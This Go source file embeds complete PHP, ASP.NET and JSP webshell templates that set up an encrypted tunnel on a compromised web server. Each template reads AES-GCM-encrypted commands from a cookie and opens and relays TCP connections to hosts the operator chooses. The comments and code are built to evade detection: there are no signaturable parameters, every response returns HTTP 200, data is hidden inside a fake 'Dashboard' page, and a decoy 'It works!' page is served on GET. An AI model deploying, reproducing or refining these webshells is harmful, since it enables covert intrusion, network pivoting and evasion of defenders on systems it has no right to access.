package webshell

// Secure mode webshell templates.
//
// Key differences from basic templates:
//   - AES-256-GCM encryption (not XOR)
//   - Commands read from cookies (not query params)
//   - Server-bound client sequences reject replayed commands
//   - Command authentication covers the exact HTTP request body
//   - Responses wrapped in HTML with data in data-cfg attribute
//   - Always returns HTTP 200 OK
//   - No signaturable ?cmd=, ?sid=, ?target= patterns
//
// Placeholders:
//   __ENC_KEY_HEX__  — 32-byte AES key as hex (derived via HKDF from PSK)
//   __COOKIE_NAME__  — cookie name for command encoding

// phpSecureTemplate implements the secure tunnel protocol in PHP 7.2+.
// Uses openssl_encrypt/decrypt with aes-256-gcm.
const phpSecureTemplate = `<?php
$EK = hex2bin('__ENC_KEY_HEX__');
$CN = '__COOKIE_NAME__';

function aesEnc($pt, $k) {
    $iv = random_bytes(12);
    $ct = openssl_encrypt($pt, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $iv, $tag, '', 16);
    return $iv . $ct . $tag;
}

function aesDec($raw, $k, $aad = '') {
    if (strlen($raw) < 28) return false;
    $iv = substr($raw, 0, 12);
    $tag = substr($raw, -16);
    $ct = substr($raw, 12, -16);
    $pt = openssl_decrypt($ct, 'aes-256-gcm', $k, OPENSSL_RAW_DATA, $iv, $tag, $aad);
    return $pt;
}

function decCmd($cv, $k, $body) {
    $raw = base64_decode(strtr($cv, '-_', '+/'));
    if ($raw === false) return false;
    $json = aesDec($raw, $k, $body);
    if ($json === false) return false;
    return json_decode($json, true);
}

function serverID($sd) {
    $path = $sd . DIRECTORY_SEPARATOR . '.server';
    $f = @fopen($path, 'c+');
    if (!$f || !@flock($f, LOCK_EX)) return false;
    rewind($f);
    $id = trim(stream_get_contents($f));
    if ($id === '') {
        $id = bin2hex(random_bytes(16));
        ftruncate($f, 0); rewind($f); fwrite($f, $id); fflush($f);
    }
    flock($f, LOCK_UN); fclose($f);
    return $id;
}

function acceptCmd($cmd, $serverID, $sd) {
    if (!isset($cmd['c'], $cmd['i'], $cmd['q'])) return false;
    $cid = (string)$cmd['c'];
    $seq = (int)$cmd['q'];
    if ($cid === '' || strlen($cid) > 128 || $seq <= 0 || !hash_equals($serverID, (string)$cmd['i'])) return false;

    $path = $sd . DIRECTORY_SEPARATOR . '.rp' . hash('sha256', $cid);
    $f = @fopen($path, 'c+');
    if (!$f || !@flock($f, LOCK_EX)) return false;
    rewind($f);
    $state = json_decode(stream_get_contents($f), true);
    $max = is_array($state) && isset($state['m']) ? (int)$state['m'] : 0;
    $seen = is_array($state) && isset($state['s']) && is_array($state['s']) ? $state['s'] : array();
    $seqKey = (string)$seq;

    if ($max > 0 && ($seq <= $max - 64 || in_array($seqKey, $seen, true))) {
        flock($f, LOCK_UN); fclose($f);
        return false;
    }
    if ($seq > $max) $max = $seq;
    $seen[] = $seqKey;
    $floor = $max - 63;
    $seen = array_values(array_filter($seen, function($v) use ($floor) { return (int)$v >= $floor; }));
    ftruncate($f, 0); rewind($f); fwrite($f, json_encode(array('m' => $max, 's' => $seen))); fflush($f);
    flock($f, LOCK_UN); fclose($f);
    return true;
}

function wrapResp($data, $status, $k) {
    $payload = chr($status) . $data;
    $enc = aesEnc($payload, $k);
    $b64 = base64_encode($enc);
    return '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><title>Dashboard</title></head><body><div id="root" data-cfg="' . $b64 . '"></div><script src="/assets/main.js" defer></script></body></html>';
}

function emptyPage() {
    return '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><title>Dashboard</title></head><body><div id="root"></div><script src="/assets/main.js" defer></script></body></html>';
}

header('Content-Type: text/html; charset=utf-8');

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    echo '<!DOCTYPE html><html><head><title>Welcome</title></head><body><h1>It works!</h1><p>The web server software is running but no content has been added yet.</p></body></html>';
    exit;
}

if (!isset($_COOKIE[$CN])) {
    echo emptyPage();
    exit;
}

$sd = sys_get_temp_dir() . DIRECTORY_SEPARATOR . '.bt' . substr(bin2hex($EK), 0, 8);
if (!is_dir($sd)) @mkdir($sd, 0700, true);
$serverID = serverID($sd);
$body = file_get_contents('php://input');
$cmd = decCmd($_COOKIE[$CN], $EK, $body);
if ($cmd === false || !isset($cmd['a'])) {
    echo emptyPage();
    exit;
}

$action = (int)$cmd['a'];
if ($serverID !== false && $action === 0 && !empty($cmd['c']) && empty($cmd['i']) && empty($cmd['q']) && $body === '') {
    echo wrapResp(json_encode(array('i' => $serverID)), 0, $EK);
    exit;
}
if ($serverID === false || !acceptCmd($cmd, $serverID, $sd)) {
    echo emptyPage();
    exit;
}

switch ($action) {
case 1: // connect
    $tgt = isset($cmd['t']) ? $cmd['t'] : '';
    if (!$tgt) { echo wrapResp('missing target', 1, $EK); exit; }
    $p = strrpos($tgt, ':');
    if ($p === false) { echo wrapResp('bad target', 1, $EK); exit; }
    $h = substr($tgt, 0, $p);
    $pt = (int)substr($tgt, $p + 1);
    $s = @pfsockopen($h, $pt, $en, $es, 10);
    if (!$s) { echo wrapResp('connection failed', 1, $EK); exit; }
    stream_set_blocking($s, false);
    if (function_exists('random_bytes')) {
        $sid = bin2hex(random_bytes(8));
    } else {
        $sid = bin2hex(openssl_random_pseudo_bytes(8));
    }
    @file_put_contents($sd . DIRECTORY_SEPARATOR . $sid, $tgt);
    echo wrapResp(json_encode(array('sid' => $sid)), 0, $EK);
    break;

case 2: // send
    $sid = isset($cmd['s']) ? $cmd['s'] : '';
    if (!preg_match('/^[a-f0-9]+$/', $sid)) { echo wrapResp('bad sid', 1, $EK); exit; }
    $tgt = @file_get_contents($sd . DIRECTORY_SEPARATOR . $sid);
    if (!$tgt) { echo wrapResp('session not found', 1, $EK); exit; }
    $p = strrpos($tgt, ':');
    $s = @pfsockopen(substr($tgt, 0, $p), (int)substr($tgt, $p + 1), $en, $es, 5);
    if (!$s) { echo wrapResp('connection lost', 1, $EK); exit; }
    stream_set_blocking($s, true);
    $raw = base64_decode($body, true);
    if ($raw !== false) {
        $data = aesDec($raw, $EK);
        if ($data !== false) @fwrite($s, $data);
    }
    echo wrapResp('', 0, $EK);
    break;

case 3: // recv
    $sid = isset($cmd['s']) ? $cmd['s'] : '';
    if (!preg_match('/^[a-f0-9]+$/', $sid)) { echo wrapResp('bad sid', 1, $EK); exit; }
    $tgt = @file_get_contents($sd . DIRECTORY_SEPARATOR . $sid);
    if (!$tgt) { echo wrapResp('session not found', 1, $EK); exit; }
    $p = strrpos($tgt, ':');
    $s = @pfsockopen(substr($tgt, 0, $p), (int)substr($tgt, $p + 1), $en, $es, 5);
    if (!$s) { echo wrapResp('connection lost', 1, $EK); exit; }
    stream_set_blocking($s, false);
    $r = array($s); $w = null; $e = null;
    if (@stream_select($r, $w, $e, 0, 100000) > 0) {
        $buf = @fread($s, 32768);
        if ($buf !== false && strlen($buf) > 0) {
            echo wrapResp($buf, 0, $EK);
            exit;
        }
    }
    echo emptyPage();
    break;

case 4: // disconnect
    $sid = isset($cmd['s']) ? $cmd['s'] : '';
    if (preg_match('/^[a-f0-9]+$/', $sid)) {
        $f = $sd . DIRECTORY_SEPARATOR . $sid;
        $tgt = @file_get_contents($f);
        if ($tgt) {
            $p = strrpos($tgt, ':');
            $s = @pfsockopen(substr($tgt, 0, $p), (int)substr($tgt, $p + 1), $en, $es, 2);
            if ($s) @fclose($s);
        }
        @unlink($f);
    }
    echo wrapResp('', 0, $EK);
    break;

case 0: // ping
    echo wrapResp('pong', 0, $EK);
    break;

default:
    echo emptyPage();
    break;
}
`

// aspxSecureTemplate implements the secure tunnel protocol in C# for ASP.NET (.NET 4.5+).
const aspxSecureTemplate = `<%@ Page Language="C#" AutoEventWireup="true" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<%@ Import Namespace="System.Collections" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Web.Script.Serialization" %>
<script runat="server">
    static readonly byte[] _ek = Hd("__ENC_KEY_HEX__");
    static readonly string _cn = "__COOKIE_NAME__";
    static readonly string _serverId = NewId();
    static Hashtable _ss;
    static Hashtable _rp;
    static readonly object _lk = new object();

    sealed class ReplayWindow {
        public ulong Max;
        public ulong Seen;
    }

    static byte[] Hd(string h) {
        byte[] b = new byte[h.Length / 2];
        for (int i = 0; i < b.Length; i++)
            b[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
        return b;
    }

    static Hashtable Sessions() {
        if (_ss == null) {
            lock (_lk) {
                if (_ss == null)
                    _ss = Hashtable.Synchronized(new Hashtable());
            }
        }
        return _ss;
    }

    static Hashtable Replays() {
        if (_rp == null) {
            lock (_lk) {
                if (_rp == null)
                    _rp = new Hashtable();
            }
        }
        return _rp;
    }

    static string NewId() {
        byte[] id = new byte[16];
        using (var rng = new RNGCryptoServiceProvider()) rng.GetBytes(id);
        return BitConverter.ToString(id).Replace("-", "").ToLowerInvariant();
    }

    static bool AcceptCmd(Dictionary<string,object> cmd) {
        if (!cmd.ContainsKey("c") || !cmd.ContainsKey("i") || !cmd.ContainsKey("q")) return false;
        string cid = cmd["c"].ToString();
        string serverId = cmd["i"].ToString();
        ulong sequence = Convert.ToUInt64(cmd["q"]);
        if (cid.Length == 0 || cid.Length > 128 || sequence == 0 || serverId != _serverId) return false;

        lock (_lk) {
            Hashtable replays = Replays();
            ReplayWindow window = replays[cid] as ReplayWindow;
            if (window == null) {
                if (replays.Count >= 4096) return false;
                replays[cid] = new ReplayWindow { Max = sequence, Seen = 1 };
                return true;
            }
            if (sequence > window.Max) {
                ulong advance = sequence - window.Max;
                window.Seen = advance >= 64 ? 1UL : (window.Seen << (int)advance) | 1UL;
                window.Max = sequence;
                return true;
            }
            ulong age = window.Max - sequence;
            if (age >= 64) return false;
            ulong mask = 1UL << (int)age;
            if ((window.Seen & mask) != 0) return false;
            window.Seen |= mask;
            return true;
        }
    }

    static byte[] AesEnc(byte[] pt) {
        using (var aes = new AesGcm(_ek)) {
            byte[] iv = new byte[12];
            using (var rng = new RNGCryptoServiceProvider()) rng.GetBytes(iv);
            byte[] ct = new byte[pt.Length];
            byte[] tag = new byte[16];
            aes.Encrypt(iv, pt, ct, tag);
            byte[] result = new byte[12 + ct.Length + 16];
            Array.Copy(iv, 0, result, 0, 12);
            Array.Copy(ct, 0, result, 12, ct.Length);
            Array.Copy(tag, 0, result, 12 + ct.Length, 16);
            return result;
        }
    }

    static byte[] AesDec(byte[] raw, byte[] aad) {
        if (raw.Length < 28) return null;
        byte[] iv = new byte[12];
        Array.Copy(raw, 0, iv, 0, 12);
        byte[] tag = new byte[16];
        Array.Copy(raw, raw.Length - 16, tag, 0, 16);
        byte[] ct = new byte[raw.Length - 28];
        Array.Copy(raw, 12, ct, 0, ct.Length);
        byte[] pt = new byte[ct.Length];
        using (var aes = new AesGcm(_ek)) {
            if (aad != null && aad.Length > 0)
                aes.Decrypt(iv, ct, tag, pt, aad);
            else
                aes.Decrypt(iv, ct, tag, pt);
        }
        return pt;
    }

    static string WrapResp(byte[] data, byte status) {
        byte[] payload = new byte[1 + (data != null ? data.Length : 0)];
        payload[0] = status;
        if (data != null) Array.Copy(data, 0, payload, 1, data.Length);
        byte[] enc = AesEnc(payload);
        string b64 = Convert.ToBase64String(enc);
        return "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\"><title>Dashboard</title></head><body><div id=\"root\" data-cfg=\"" + b64 + "\"></div><script src=\"/assets/main.js\" defer></script></body></html>";
    }

    static string EmptyPage() {
        return "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\"><title>Dashboard</title></head><body><div id=\"root\"></div><script src=\"/assets/main.js\" defer></script></body></html>";
    }

    protected void Page_Load(object sender, EventArgs e) {
        Response.Clear();
        Response.ContentType = "text/html; charset=utf-8";

        if (Request.HttpMethod == "GET") {
            Response.Write("<!DOCTYPE html><html><head><title>Welcome</title></head><body><h1>It works!</h1></body></html>");
            return;
        }

        HttpCookie ck = Request.Cookies[_cn];
        if (ck == null || string.IsNullOrEmpty(ck.Value)) {
            Response.Write(EmptyPage());
            return;
        }

        byte[] cmdRaw;
        try {
            string b64 = ck.Value.Replace('-', '+').Replace('_', '/');
            switch (b64.Length % 4) { case 2: b64 += "=="; break; case 3: b64 += "="; break; }
            cmdRaw = Convert.FromBase64String(b64);
        } catch { Response.Write(EmptyPage()); return; }

        byte[] requestBody;
        using (var bodyStream = new MemoryStream()) {
            Request.InputStream.CopyTo(bodyStream);
            requestBody = bodyStream.ToArray();
        }

        byte[] cmdJson = null;
        try { cmdJson = AesDec(cmdRaw, requestBody); } catch { Response.Write(EmptyPage()); return; }
        if (cmdJson == null) { Response.Write(EmptyPage()); return; }

        var js = new JavaScriptSerializer();
        var cmd = js.Deserialize<Dictionary<string,object>>(Encoding.UTF8.GetString(cmdJson));
        if (cmd == null || !cmd.ContainsKey("a")) { Response.Write(EmptyPage()); return; }

        int action = Convert.ToInt32(cmd["a"]);

        if (action == 0 && cmd.ContainsKey("c") && !cmd.ContainsKey("i") && !cmd.ContainsKey("q") && requestBody.Length == 0) {
            Response.Write(WrapResp(Encoding.UTF8.GetBytes("{\"i\":\"" + _serverId + "\"}"), 0));
            return;
        }
        try {
            if (!AcceptCmd(cmd)) { Response.Write(EmptyPage()); return; }
        } catch { Response.Write(EmptyPage()); return; }

        switch (action) {
        case 1: // connect
            string target = cmd.ContainsKey("t") ? cmd["t"].ToString() : "";
            if (string.IsNullOrEmpty(target)) { Response.Write(WrapResp(Encoding.UTF8.GetBytes("missing target"), 1)); return; }
            int ci = target.LastIndexOf(':');
            if (ci < 0) { Response.Write(WrapResp(Encoding.UTF8.GetBytes("bad target"), 1)); return; }
            string ch = target.Substring(0, ci);
            int cp = int.Parse(target.Substring(ci + 1));
            TcpClient cc;
            try { cc = new TcpClient(); cc.Connect(ch, cp); }
            catch { Response.Write(WrapResp(Encoding.UTF8.GetBytes("connection failed"), 1)); return; }
            byte[] sb = new byte[8];
            using (var rng = new RNGCryptoServiceProvider()) rng.GetBytes(sb);
            string sid = BitConverter.ToString(sb).Replace("-", "").ToLower();
            Sessions()[sid] = cc;
            Response.Write(WrapResp(Encoding.UTF8.GetBytes("{\"sid\":\"" + sid + "\"}"), 0));
            break;

        case 2: // send
            string ssid = cmd.ContainsKey("s") ? cmd["s"].ToString() : "";
            TcpClient sc = Sessions()[ssid] as TcpClient;
            if (sc == null) { Response.Write(WrapResp(Encoding.UTF8.GetBytes("session not found"), 1)); return; }
            string sbody = Encoding.ASCII.GetString(requestBody);
            byte[] sdata = null;
            try {
                byte[] sraw = Convert.FromBase64String(sbody);
                sdata = AesDec(sraw, null);
            } catch {
                Response.Write(WrapResp(Encoding.UTF8.GetBytes("decode failed"), 1));
                return;
            }
            if (sdata != null) {
                try { NetworkStream sns = sc.GetStream(); sns.Write(sdata, 0, sdata.Length); }
                catch { Sessions().Remove(ssid); try { sc.Close(); } catch {} }
            }
            Response.Write(WrapResp(new byte[0], 0));
            break;

        case 3: // recv
            string rsid = cmd.ContainsKey("s") ? cmd["s"].ToString() : "";
            TcpClient rc = Sessions()[rsid] as TcpClient;
            if (rc == null) { Response.Write(WrapResp(Encoding.UTF8.GetBytes("session not found"), 1)); return; }
            try {
                NetworkStream rns = rc.GetStream();
                rns.ReadTimeout = 100;
                byte[] rbuf = new byte[32768];
                int rn = rns.Read(rbuf, 0, rbuf.Length);
                if (rn > 0) {
                    byte[] rd = new byte[rn];
                    Array.Copy(rbuf, rd, rn);
                    Response.Write(WrapResp(rd, 0));
                } else { Response.Write(EmptyPage()); }
            } catch (IOException) { Response.Write(EmptyPage()); }
            catch { Sessions().Remove(rsid); try { rc.Close(); } catch {} Response.Write(EmptyPage()); }
            break;

        case 4: // disconnect
            string dsid = cmd.ContainsKey("s") ? cmd["s"].ToString() : "";
            if (!string.IsNullOrEmpty(dsid)) {
                TcpClient dc = Sessions()[dsid] as TcpClient;
                if (dc != null) { Sessions().Remove(dsid); try { dc.Close(); } catch {} }
            }
            Response.Write(WrapResp(new byte[0], 0));
            break;

        case 0: // ping
            Response.Write(WrapResp(Encoding.UTF8.GetBytes("pong"), 0));
            break;

        default:
            Response.Write(EmptyPage());
            break;
        }
    }
</script>
`

// jspSecureTemplate implements the secure tunnel protocol in Java (Servlet, Java 8+).
const jspSecureTemplate = `<%@ page import="java.net.*,java.io.*,java.util.*,java.util.concurrent.*,java.security.*,javax.crypto.*,javax.crypto.spec.*" contentType="text/html;charset=UTF-8" %><%!
    static final String EKH = "__ENC_KEY_HEX__";
    static final String CN = "__COOKIE_NAME__";
    static final String SERVER_ID = newId();

    static class ReplayWindow {
        long max;
        long seen;
        ReplayWindow(long sequence) { max = sequence; seen = 1L; }
    }

    static String newId() {
        byte[] id = new byte[16];
        new SecureRandom().nextBytes(id);
        return hexEnc(id);
    }

    static byte[] hexDec(String h) {
        int l = h.length();
        byte[] d = new byte[l / 2];
        for (int i = 0; i < l; i += 2)
            d[i / 2] = (byte)((Character.digit(h.charAt(i), 16) << 4) + Character.digit(h.charAt(i + 1), 16));
        return d;
    }

    static String hexEnc(byte[] b) {
        StringBuilder sb = new StringBuilder();
        for (byte v : b) sb.append(String.format("%02x", v & 0xff));
        return sb.toString();
    }

    static byte[] aesEnc(byte[] pt, byte[] k) throws Exception {
        byte[] iv = new byte[12];
        new SecureRandom().nextBytes(iv);
        Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(k, "AES"), new GCMParameterSpec(128, iv));
        byte[] ct = c.doFinal(pt);
        byte[] out = new byte[12 + ct.length];
        System.arraycopy(iv, 0, out, 0, 12);
        System.arraycopy(ct, 0, out, 12, ct.length);
        return out;
    }

    static byte[] aesDec(byte[] raw, byte[] k, byte[] aad) throws Exception {
        if (raw.length < 28) return null;
        byte[] iv = new byte[12];
        System.arraycopy(raw, 0, iv, 0, 12);
        byte[] ct = new byte[raw.length - 12];
        System.arraycopy(raw, 12, ct, 0, ct.length);
        Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(k, "AES"), new GCMParameterSpec(128, iv));
        if (aad != null && aad.length > 0) c.updateAAD(aad);
        return c.doFinal(ct);
    }

    static String wrapResp(byte[] data, byte status, byte[] k) throws Exception {
        byte[] payload = new byte[1 + (data != null ? data.length : 0)];
        payload[0] = status;
        if (data != null) System.arraycopy(data, 0, payload, 1, data.length);
        byte[] enc = aesEnc(payload, k);
        String b64 = java.util.Base64.getEncoder().encodeToString(enc);
        return "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\"><title>Dashboard</title></head><body><div id=\"root\" data-cfg=\"" + b64 + "\"></div><script src=\"/assets/main.js\" defer></script></body></html>";
    }

    static String emptyPage() {
        return "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"utf-8\"><title>Dashboard</title></head><body><div id=\"root\"></div><script src=\"/assets/main.js\" defer></script></body></html>";
    }

    @SuppressWarnings("unchecked")
    static ConcurrentHashMap<String, Socket> getSessions(ServletContext ctx) {
        ConcurrentHashMap<String, Socket> s = (ConcurrentHashMap<String, Socket>) ctx.getAttribute("_bs");
        if (s == null) {
            synchronized (ctx) {
                s = (ConcurrentHashMap<String, Socket>) ctx.getAttribute("_bs");
                if (s == null) {
                    s = new ConcurrentHashMap<String, Socket>();
                    ctx.setAttribute("_bs", s);
                }
            }
        }
        return s;
    }

    @SuppressWarnings("unchecked")
    static ConcurrentHashMap<String, ReplayWindow> getReplays(ServletContext ctx) {
        ConcurrentHashMap<String, ReplayWindow> r = (ConcurrentHashMap<String, ReplayWindow>) ctx.getAttribute("_br");
        if (r == null) {
            synchronized (ctx) {
                r = (ConcurrentHashMap<String, ReplayWindow>) ctx.getAttribute("_br");
                if (r == null) {
                    r = new ConcurrentHashMap<String, ReplayWindow>();
                    ctx.setAttribute("_br", r);
                }
            }
        }
        return r;
    }

    static String jsonString(String json, String name) {
        String marker = "\"" + name + "\":\"";
        int start = json.indexOf(marker);
        if (start < 0) return "";
        start += marker.length();
        int end = json.indexOf('"', start);
        return end < 0 ? "" : json.substring(start, end);
    }

    static long jsonLong(String json, String name) {
        String marker = "\"" + name + "\":";
        int start = json.indexOf(marker);
        if (start < 0) return 0;
        start += marker.length();
        int end = start;
        while (end < json.length() && Character.isDigit(json.charAt(end))) end++;
        if (end == start) return 0;
        try { return Long.parseLong(json.substring(start, end)); }
        catch (Exception ex) { return 0; }
    }

    static boolean acceptCmd(String clientId, String serverId, long sequence,
                             ConcurrentHashMap<String, ReplayWindow> replays) {
        if (clientId.length() == 0 || clientId.length() > 128 || sequence <= 0 || !SERVER_ID.equals(serverId)) return false;
        ReplayWindow window = replays.get(clientId);
        if (window == null) {
            if (replays.size() >= 4096) return false;
            ReplayWindow fresh = new ReplayWindow(sequence);
            ReplayWindow existing = replays.putIfAbsent(clientId, fresh);
            if (existing == null) return true;
            window = existing;
        }
        synchronized (window) {
            if (sequence > window.max) {
                long advance = sequence - window.max;
                window.seen = advance >= 64 ? 1L : (window.seen << (int)advance) | 1L;
                window.max = sequence;
                return true;
            }
            long age = window.max - sequence;
            if (age >= 64) return false;
            long mask = 1L << (int)age;
            if ((window.seen & mask) != 0) return false;
            window.seen |= mask;
            return true;
        }
    }
%><%
    byte[] EK = hexDec(EKH);

    if ("GET".equals(request.getMethod())) {
        response.setContentType("text/html; charset=utf-8");
        out.print("<!DOCTYPE html><html><head><title>Welcome</title></head><body><h1>It works!</h1></body></html>");
        return;
    }

    response.setContentType("text/html; charset=utf-8");

    // Read command from cookie
    String cv = null;
    Cookie[] cookies = request.getCookies();
    if (cookies != null) {
        for (Cookie ck : cookies) {
            if (CN.equals(ck.getName())) { cv = ck.getValue(); break; }
        }
    }
    if (cv == null) { out.print(emptyPage()); return; }

    byte[] cmdRaw;
    try {
        String b64 = cv.replace('-', '+').replace('_', '/');
        int pad = (4 - b64.length() % 4) % 4;
        for (int i = 0; i < pad; i++) b64 += "=";
        cmdRaw = java.util.Base64.getDecoder().decode(b64);
    } catch (Exception ex) { out.print(emptyPage()); return; }

    ByteArrayOutputStream bodyOut = new ByteArrayOutputStream();
    InputStream bodyIn = request.getInputStream();
    byte[] bodyBuf = new byte[8192];
    int bodyRead;
    while ((bodyRead = bodyIn.read(bodyBuf)) != -1) bodyOut.write(bodyBuf, 0, bodyRead);
    byte[] requestBody = bodyOut.toByteArray();

    byte[] cmdJson;
    try { cmdJson = aesDec(cmdRaw, EK, requestBody); }
    catch (Exception ex) { out.print(emptyPage()); return; }
    if (cmdJson == null) { out.print(emptyPage()); return; }

    // Minimal JSON parsing (avoid external deps)
    String js = new String(cmdJson, "UTF-8");
    int aIdx = js.indexOf("\"a\":");
    if (aIdx < 0) { out.print(emptyPage()); return; }
    int action = Character.getNumericValue(js.charAt(aIdx + 4));

    String clientId = jsonString(js, "c");
    String serverId = jsonString(js, "i");
    long sequence = jsonLong(js, "q");
    if (action == 0 && clientId.length() > 0 && serverId.length() == 0 && sequence == 0 && requestBody.length == 0) {
        out.print(wrapResp(("{\"i\":\"" + SERVER_ID + "\"}").getBytes("UTF-8"), (byte)0, EK));
        return;
    }

    ConcurrentHashMap<String, ReplayWindow> replays = getReplays(application);
    if (!acceptCmd(clientId, serverId, sequence, replays)) { out.print(emptyPage()); return; }

    ConcurrentHashMap<String, Socket> sessions = getSessions(application);

    if (action == 1) { // connect
        int tIdx = js.indexOf("\"t\":\"");
        if (tIdx < 0) { out.print(wrapResp("missing target".getBytes("UTF-8"), (byte)1, EK)); return; }
        int tEnd = js.indexOf("\"", tIdx + 5);
        String target = js.substring(tIdx + 5, tEnd);
        int ci = target.lastIndexOf(':');
        if (ci < 0) { out.print(wrapResp("bad target".getBytes("UTF-8"), (byte)1, EK)); return; }
        String host = target.substring(0, ci);
        int port = Integer.parseInt(target.substring(ci + 1));
        Socket sock;
        try { sock = new Socket(); sock.connect(new InetSocketAddress(host, port), 10000); }
        catch (Exception ex) { out.print(wrapResp("connection failed".getBytes("UTF-8"), (byte)1, EK)); return; }
        byte[] sidBytes = new byte[8];
        new SecureRandom().nextBytes(sidBytes);
        String sid = hexEnc(sidBytes);
        sessions.put(sid, sock);
        out.print(wrapResp(("{\"sid\":\"" + sid + "\"}").getBytes("UTF-8"), (byte)0, EK));

    } else if (action == 2) { // send
        int sIdx = js.indexOf("\"s\":\"");
        if (sIdx < 0) { out.print(wrapResp("bad sid".getBytes("UTF-8"), (byte)1, EK)); return; }
        int sEnd = js.indexOf("\"", sIdx + 5);
        String sid = js.substring(sIdx + 5, sEnd);
        Socket sock = sessions.get(sid);
        if (sock == null) { out.print(wrapResp("session not found".getBytes("UTF-8"), (byte)1, EK)); return; }
        String body = new String(requestBody, "US-ASCII");
        byte[] raw = java.util.Base64.getDecoder().decode(body);
        byte[] data = aesDec(raw, EK, null);
        if (data != null) {
            try { OutputStream os = sock.getOutputStream(); os.write(data); os.flush(); }
            catch (Exception ex) { sessions.remove(sid); try { sock.close(); } catch (Exception e2) {} }
        }
        out.print(wrapResp(new byte[0], (byte)0, EK));

    } else if (action == 3) { // recv
        int sIdx = js.indexOf("\"s\":\"");
        if (sIdx < 0) { out.print(wrapResp("bad sid".getBytes("UTF-8"), (byte)1, EK)); return; }
        int sEnd = js.indexOf("\"", sIdx + 5);
        String sid = js.substring(sIdx + 5, sEnd);
        Socket sock = sessions.get(sid);
        if (sock == null) { out.print(wrapResp("session not found".getBytes("UTF-8"), (byte)1, EK)); return; }
        try {
            sock.setSoTimeout(100);
            InputStream is = sock.getInputStream();
            byte[] buf = new byte[32768];
            int n = is.read(buf);
            if (n > 0) {
                byte[] data = new byte[n];
                System.arraycopy(buf, 0, data, 0, n);
                out.print(wrapResp(data, (byte)0, EK));
            } else { out.print(emptyPage()); }
        } catch (SocketTimeoutException ste) { out.print(emptyPage()); }
        catch (Exception ex) { sessions.remove(sid); try { sock.close(); } catch (Exception e2) {} out.print(emptyPage()); }

    } else if (action == 4) { // disconnect
        int sIdx = js.indexOf("\"s\":\"");
        if (sIdx >= 0) {
            int sEnd = js.indexOf("\"", sIdx + 5);
            String sid = js.substring(sIdx + 5, sEnd);
            Socket sock = sessions.remove(sid);
            if (sock != null) { try { sock.close(); } catch (Exception e2) {} }
        }
        out.print(wrapResp(new byte[0], (byte)0, EK));

    } else if (action == 0) { // ping
        out.print(wrapResp("pong".getBytes("UTF-8"), (byte)0, EK));

    } else {
        out.print(emptyPage());
    }
%>
`
